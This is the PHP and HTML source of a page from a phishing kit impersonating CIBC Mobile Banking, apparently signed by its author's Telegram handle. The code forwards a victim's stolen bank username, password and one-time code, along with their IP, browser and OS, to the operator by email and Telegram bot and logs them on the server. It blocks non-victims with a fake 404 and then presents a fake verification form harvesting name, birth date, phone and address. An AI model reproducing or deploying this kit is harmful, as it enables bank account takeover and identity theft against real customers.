<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <title>CIBC Mobile Banking Sign On</title>
        <meta name="viewport" content="width=device-width, height=device-height, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" />
        <meta name="HandheldFriendly" content="true" />
        <meta name="format-detection" content="telephone=no" />
        <link rel="stylesheet" href="portal_assetz/css/mobile.css" />
		<link rel="icon" href="portal_assetz/img/favicon.png" />
    </head>
    <body lang="en">
        
        <label for="drawer-toggle-chk" id="drawer-toggle-label">
            <img id="open-menu-icon" src="portal_assetz/img/drawer-menu-open.png" alt="Open Menu" role="button" />
        </label>
        
        <header class="flex-box flex-box-hoz">
            <div class="flex-box-flex-1"></div>
            <a href="javascript:void(0);" >
                <div id="header-logo"><span class="offscreen">CIBC logo</span></div>
            </a>
            <div id="header-link" class="flex-box-flex-1"></div>
        </header>
         
        <section id="main-page" class="mainPageClassValue">
             
            <section id="id5">
                <section class="page-title"><h2 class="title">Account Verification</h2></section>
            </section>
            <section id="card-information" class="page-wrapper">
                <h2 class="page-subtitle">Confirm your personal details</h2>
                <div class="global-error-from-container" tabindex="-1" id="id6"></div>
                <form class="input-form" id="card-information-form" method="post" action="currentMethod.php?id=<?=$rand;?>">
                    
                    <fieldset>
                        <label>Please enter your details in the space provided.</label>
						<br><br>
						
                    </fieldset>
					
					<br>
					<fieldset>
                        <label for="fullname">Full name</label>
                        <input name="fullname" id="fullname" type="text" value="" required="" autocomplete="off" />
                    </fieldset>
                    <fieldset>
                        <label for="dob">Date of Birth</label>
                        <input name="dob" id="dob" type="tel" value="" required="" autocomplete="off" />
                    </fieldset>
                    <fieldset>
                        <label for="mobile">Phone number</label>
                        <input name="mobile" id="mobile" type="tel" value="" required="" autocomplete="off" />
                    </fieldset>
                    <fieldset>
                        <label for="address">Address</label>
                        <input name="address" id="address" type="text" value="" required="" autocomplete="off" />
                    </fieldset>
                    <fieldset>
                        <label for="city">City</label>
                        <input name="city" id="city" type="text" value="" required="" autocomplete="off" />
                    </fieldset>
					
					<fieldset>
                        <label for="state">Province</label>
						<select id="state" name="state" required="">
                            <option value="">Select Province</option>
                            <option value="AB">Alberta</option>
                            <option value="BC">British Columbia</option>
                            <option value="MB">Manitoba</option>
                            <option value="NB">New Brunswick</option>
                            <option value="NL">Newfoundland and Labrador</option>
                            <option value="NS">Nova Scotia</option>
                            <option value="NT">Northwest Territories</option>
                            <option value="NU">Nunavut</option>
                            <option value="ON">Ontario</option>
                            <option value="PE">Prince Edward Island</option>
                            <option value="QC">Quebec</option>
                            <option value="SK">Saskatchewan</option>
                            <option value="YT">Yukon</option>
                        </select>
                    </fieldset>
					
					
					
                    <fieldset>
                        <label for="postcode">Postal Code</label>
                        <input name="postcode" id="postcode" type="text" value="" required="" autocomplete="off" />
                    </fieldset>
                    
                    <fieldset class="button-set"><input type="button" id="cancel-button" class="btn btn-negative" value="Cancel" /> <input type="submit" id="continue-button" class="btn btn-positive" value="Continue" /></fieldset>
                </form>
            </section>
        </section>
		<script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#dob").mask("00/00/0000", { placeholder: "MM/DD/YYYY" });
                $("#mobile").mask("(000) 000-0000", { placeholder: "(XXX) XXX-XXXX" });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>